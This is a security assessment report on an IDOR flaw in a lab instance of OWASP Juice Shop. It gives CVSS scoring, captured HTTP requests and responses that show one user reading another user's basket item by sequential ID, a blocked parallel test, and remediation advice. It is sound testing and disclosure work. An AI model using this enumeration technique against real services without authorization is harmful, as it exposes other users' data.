# IDOR on `GET /api/BasketItems/{id}` (Cross-Tenant Basket Item Access)

## Summary
An authenticated `customer`-role user can retrieve another user's basket item by directly requesting its sequential numeric ID, with no ownership check. Our test account's own basket ID (`bid`) was `6` (per the login response), yet `GET /api/BasketItems/1` returned `200 OK` with a basket item belonging to `BasketId: 1` — a different basket, therefore a different user's data. A parallel test against `GET /api/Addresss/1` was **blocked** (`400`, `"Malicious activity detected."`) — Juice Shop has working anti-IDOR middleware protecting the `Addresss`/`Cards` resources specifically, so this finding is scoped to `BasketItems` only.

## Severity

**CVSS 3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:L/I:N/A:N`
**Base Score:** 4.3 (Medium)

**Metric rationale** — based strictly on the two requests captured below:
- **Attack Vector (AV): Network**
- **Attack Complexity (AC): Low** — a single `GET` with a guessable sequential integer ID.
- **Privileges Required (PR): Low** — any authenticated `customer` account works; no elevated role needed.
- **User Interaction (UI): None**
- **Scope (S): Unchanged**
- **Confidentiality (C): Low** — I only requested and confirmed disclosure of one object (`BasketItems/1`: `ProductId`, `BasketId`, `quantity`, timestamps — commerce metadata, not PII or credentials). I did not enumerate further IDs (`2`, `3`, ...) to demonstrate mass extraction of the whole table in this session, so I'm scoring against what was actually demonstrated (single-object disclosure), not the theoretical mass-enumeration outcome. **Not included in this score:** given IDs are sequential and no ownership check was observed, systematic enumeration across all `BasketItems` IDs is highly likely to work and would justify a `High` rescoring — that specific mass-enumeration was not tested, so I'm not scoring for it here.
- **Integrity (I): None** — only `GET` tested.
- **Availability (A): None**

## Affected Endpoint(s)
- `GET /api/BasketItems/{id}` — **vulnerable**, confirmed cross-tenant read with no ownership check.
- `GET /api/Addresss/{id}` — **not vulnerable in this test**; protected by app-level anti-tampering middleware (see reproduction step 3).

Target: OWASP Juice Shop, Docker container `juice-shop` on kali (`192.168.100.11:3000`), reached via the SSH tunnel workaround documented in `methodology/environment-notes.md` (`ssh -N -L 13000:localhost:3000 kali`, Burp → `http://127.0.0.1:13000`). Authenticated as the `tester-a1b2@example.com` account (`id:25`, `bid:6`) created for this test pass.

## Reproduction Steps

**1. Request another user's basket item by sequential ID**
```
GET /api/BasketItems/1 HTTP/1.1
Host: 127.0.0.1:13000
Authorization: Bearer <tester-a1b2@example.com JWT, bid:6>
Accept: application/json
Connection: close

```
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 154
ETag: W/"9a-Dc/HoVAdQihRLG9SqIC37mGrH2c"

{"status":"success","data":{"ProductId":1,"BasketId":1,"id":1,"quantity":2,"createdAt":"2026-09-20T17:26:36.066Z","updatedAt":"2026-09-20T17:26:36.066Z"}}
```
Note `BasketId: 1` in the response — our authenticated session's own basket is `bid: 6` (confirmed at login), so this is a different user's basket item, retrieved successfully.

**2. Reproduced** — the identical request was sent again immediately after:
```
HTTP/1.1 200 OK
Content-Type: application/json; charset=utf-8
Content-Length: 154
ETag: W/"9a-Dc/HoVAdQihRLG9SqIC37mGrH2c"

{"status":"success","data":{"ProductId":1,"BasketId":1,"id":1,"quantity":2,"createdAt":"2026-09-20T17:26:36.066Z","updatedAt":"2026-09-20T17:26:36.066Z"}}
```
Byte-for-byte identical (same `ETag`, same `Content-Length`, same body) — confirmed reproducible, not a fluke.

**3. Parallel test on `/api/Addresss/{id}` — blocked (recorded here for context, full negative entry in `methodology/juice-shop-tested-negatives.md`)**
```
GET /api/Addresss/1 HTTP/1.1
Host: 127.0.0.1:13000
Authorization: Bearer <tester-a1b2@example.com JWT, bid:6>
Accept: application/json
Connection: close

```
```
HTTP/1.1 400 Bad Request
Content-Type: application/json; charset=utf-8
Content-Length: 56

{"status":"error","data":"Malicious activity detected."}
```

## Impact
Based strictly on the evidence above: an authenticated low-privilege user can read another specific user's basket item (product ID and quantity) by ID, without any ownership check, on the `BasketItems` resource. Given sequential integer IDs and no per-ID protection observed on this specific resource, this is very likely enumerable across the full table, though that broader claim was not tested in this session. The `Addresss` resource, which would have been higher-impact (PII), was found to be actively protected against exactly this technique.

## Remediation
- Add an ownership check to `GET /api/BasketItems/:id` (and the corresponding `PUT`/`DELETE` routes if not already covered) requiring the requesting user's `bid` to match the item's `BasketId`, mirroring the protection already implemented on `Addresss`/`Cards`.
- Consider extending the same anti-tampering middleware used for `Addresss`/`Cards` to cover `BasketItems`.

## References
- CWE-639: Authorization Bypass Through User-Controlled Key (IDOR)
- OWASP API Security Top 10: API1:2023 Broken Object Level Authorization
- `methodology/juice-shop-hypotheses.md` — hypothesis #2
- `methodology/juice-shop-tested-negatives.md` — `Addresss` negative result from the same test pass
